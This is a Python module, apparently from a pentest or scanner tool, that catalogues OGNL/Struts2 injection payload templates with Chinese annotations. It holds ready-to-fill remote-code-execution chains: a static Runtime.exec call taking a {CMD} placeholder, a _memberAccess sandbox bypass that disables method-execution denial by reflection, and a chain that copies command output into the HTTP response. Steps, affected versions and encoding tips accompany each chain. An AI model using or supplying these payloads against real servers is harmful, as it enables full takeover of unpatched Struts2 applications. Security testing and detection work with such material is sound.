"""OGNL object-chain skeletons (Struts2 and standalone OGNL)."""

from __future__ import annotations

from .base import chain

_MEMBER_ACCESS_PREFIX = (
    '%{#context["xwork.MethodAccessor.denyMethodExecution"]=false,'
    '#f=#_memberAccess.getClass().getDeclaredField("allowStaticMethodAccess"),'
    '#f.setAccessible(true),#f.set(#_memberAccess,true),'
)

CHAINS = (
    chain(
        id="ognl-static-runtime",
        engine="ognl",
        name="OGNL 静态方法→Runtime",
        category="rce",
        chain_skeleton="%{@java.lang.Runtime@getRuntime().exec('{CMD}')}",
        entry_object="@java.lang.Runtime@ 静态方法",
        steps=(
            "使用 OGNL 静态方法语法 @class@method",
            "调用 @java.lang.Runtime@getRuntime()",
            "exec('{CMD}') 触发表达式求值",
        ),
        engine_version="OGNL / Struts2；具体版本影响 _memberAccess 与静态方法策略",
        prerequisites=("允许静态方法访问", "方法安全策略未阻断 Runtime.exec"),
        limitations="Struts2 的 SecurityMemberAccess/allowStaticMethodAccess 与 OGNL 版本会限制；独立 OGNL 需由 OgnlContext 决定。",
        placeholder_names=("CMD",),
        risk_note="静态方法访问受 Struts2/OGNL 安全策略限制；高版本通常需要额外条件。",
    ),
    chain(
        id="ognl-sandbox-bypass",
        engine="ognl",
        name="OGNL _memberAccess 沙箱绕过",
        category="sandbox_bypass",
        chain_skeleton=_MEMBER_ACCESS_PREFIX + "@java.lang.Runtime@getRuntime().exec('{CMD}')}",
        entry_object="#context / #_memberAccess",
        steps=(
            "#context['xwork.MethodAccessor.denyMethodExecution']=false 关闭方法执行拒绝",
            "反射取得 _memberAccess 的 allowStaticMethodAccess 字段并 setAccessible(true)",
            "把 allowStaticMethodAccess 设为 true",
            "调用 @java.lang.Runtime@getRuntime().exec('{CMD}')",
        ),
        engine_version="Struts2 6.x 及以下（7.x 需额外白名单/不同条件）",
        prerequisites=("可访问 #context/#_memberAccess", "允许反射 setAccessible/字段修改", "Struts2 版本与安全成员访问配置允许"),
        limitations="Struts2 7.x 默认启用更严格的安全成员访问（如需要白名单、Expression 等不同原语），本链可能失败；每次请求的安全对象重建与版本补丁也会影响。",
        placeholder_names=("CMD",),
        risk_note="Struts2 6.x 及以下常见绕法；7.x 需额外白名单/新原语，禁止据此断言所有版本可用。",
    ),
    chain(
        id="ognl-read-output",
        engine="ognl",
        name="OGNL 执行并回写输出（Struts2 上下文）",
        category="rce",
        chain_skeleton=(
            _MEMBER_ACCESS_PREFIX
            + "#p=@java.lang.Runtime@getRuntime().exec('{CMD}'),"
            + "#ros=@org.apache.struts2.ServletActionContext@getResponse().getOutputStream(),"
            + "@org.apache.commons.io.IOUtils@copy(#p.getInputStream(),#ros)}"
        ),
        entry_object="#context / #_memberAccess + Struts2 ServletActionContext + commons-io",
        steps=(
            "先执行 _memberAccess/allowStaticMethodAccess 绕过",
            "Runtime.exec('{CMD}') 得到 #p",
            "从 ServletActionContext 取 response 的 OutputStream 为 #ros",
            "用 commons-io IOUtils.copy(#p.getInputStream(), #ros) 回写输出",
        ),
        engine_version="Struts2 6.x 及以下；依赖 Struts2 ServletActionContext + commons-io",
        prerequisites=("_memberAccess 绕过条件成立", "处于 Struts2 Servlet 请求上下文", "commons-io 在 classpath"),
        limitations="依赖 Struts2 的 ServletActionContext 与 commons-io；7.x 沙箱、响应已提交或输出流关闭都会影响。",
        placeholder_names=("CMD",),
        risk_note="回写链依赖 Struts2 上下文/commons-io；Struts2 7.x 的安全策略变化需先核对。",
    ),
    chain(
        id="ognl-ioUtils",
        engine="ognl",
        name="OGNL IOUtils 复制流辅助骨架",
        category="rce",
        chain_skeleton="@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)",
        entry_object="IOUtils 静态方法（需自行提供 #process/#ros）",
        steps=(
            "此条目仅展示流复制原语",
            "前置需自行定义 #process（Runtime.exec 结果）与 #ros（响应输出流）",
            "在 Struts2/OGNL 上下文中按需拼装",
        ),
        engine_version="OGNL + commons-io",
        prerequisites=("commons-io 在 classpath", "#process/#ros 已定义"),
        limitations="只是辅助骨架，不是独立完整链；缺少前置变量时不成立。",
        placeholder_names=(),
        risk_note="仅流复制原语；需与执行链组合并自备变量定义，不代表完整载荷。",
    ),
    chain(
        id="ognl-sandbox-note",
        engine="ognl",
        name="OGNL SecurityMemberAccess 说明",
        category="sandbox_bypass",
        chain_skeleton="<!-- SecurityMemberAccess 在请求间创建/复用；Struts2 7.x 需要额外白名单与不同原语；# 需视传输编码为 %23；_memberAccess 访问随版本变化 -->",
        entry_object="不适用（说明性条目）",
        steps=(
            "核对 Struts2 版本与 SecurityMemberAccess 配置",
            "核对 allowStaticMethodAccess、denyMethodExecution 与白名单策略",
            "注意 URL/参数编码层可能拦截 # 等字符",
        ),
        engine_version="Struts2 6.x / 7.x",
        prerequisites=("已确认 Struts2 版本", "已确认安全成员访问/白名单配置"),
        limitations="说明性条目，不含载荷。",
        placeholder_names=(),
        risk_note="Struts2 7.x 需要额外白名单/原语；不同版本安全成员访问行为差异大。",
    ),
)

__all__ = ["CHAINS"]
